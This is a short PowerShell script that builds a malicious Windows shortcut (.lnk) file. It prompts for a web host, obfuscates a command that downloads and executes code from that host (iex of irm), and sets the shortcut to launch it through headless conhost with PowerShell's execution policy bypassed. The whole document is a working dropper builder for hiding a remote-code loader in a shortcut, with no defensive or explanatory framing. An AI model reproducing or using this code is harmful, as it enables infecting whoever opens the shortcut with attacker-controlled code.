$web = Read-Host "Webhost"
gc obfuscate.ps1|out-string|iex
$content = obfuscate ";iex (irm '$web')" -reduce
$s = (New-Object -c WScript.Shell).CreateShortcut("$rand.lnk")
$s.TargetPath = "conhost.exe"
$s.Arguments = "--headless powershell -ep bypass -c '$content'"
$s.Save()